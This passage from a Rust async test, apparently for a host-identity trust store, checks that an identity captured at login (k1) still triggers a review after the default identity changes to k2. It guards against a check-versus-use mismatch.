    f.trust.note((&data, &was), (&data, &now)).await.unwrap();
    f.trust
        .accept(
            &f.hosts,
            Some(&f.snippets),
            &now,
            &[(Subject::Identity("k2".into()), Fingerprint([2; 32]))],
        )
        .await
        .unwrap();
    // The login resolved k1 and will read k1; then the default moves to k2.
    let captured = {
        let inventory = f.hosts.reading().await;
        f.hosts.identity_in(&inventory, &hid("mine")).unwrap()
    };
    assert_eq!(
        captured.as_ref().map(tauminus_domain::IdentityId::as_str),
        Some("k1")
    );
    *source.0.lock().unwrap() = Some("k2");
    let check = async |identity: Option<&tauminus_domain::IdentityId>| {
        f.trust
            .check_with(
                &f.hosts,
                Some(&f.snippets),
                async |_| now.clone(),
                &hid("mine"),
                identity,
            )
            .await
    };
    // Checked for the identity that is read: refused, by name.
    match check(captured.as_ref()).await {
        Err(TrustError::NeedsReview(review)) => {
            assert_eq!(review.subject, Subject::Identity("k1".into()));
        }
        other => panic!("{other:?}"),
    }
    // Resolving again would have approved k2 and let k1 be read.
    f.trust
        .check(
            &f.hosts,
            Some(&f.snippets),
            async |_| now.clone(),
            &hid("mine"),
        )
        .await
        .unwrap();
}
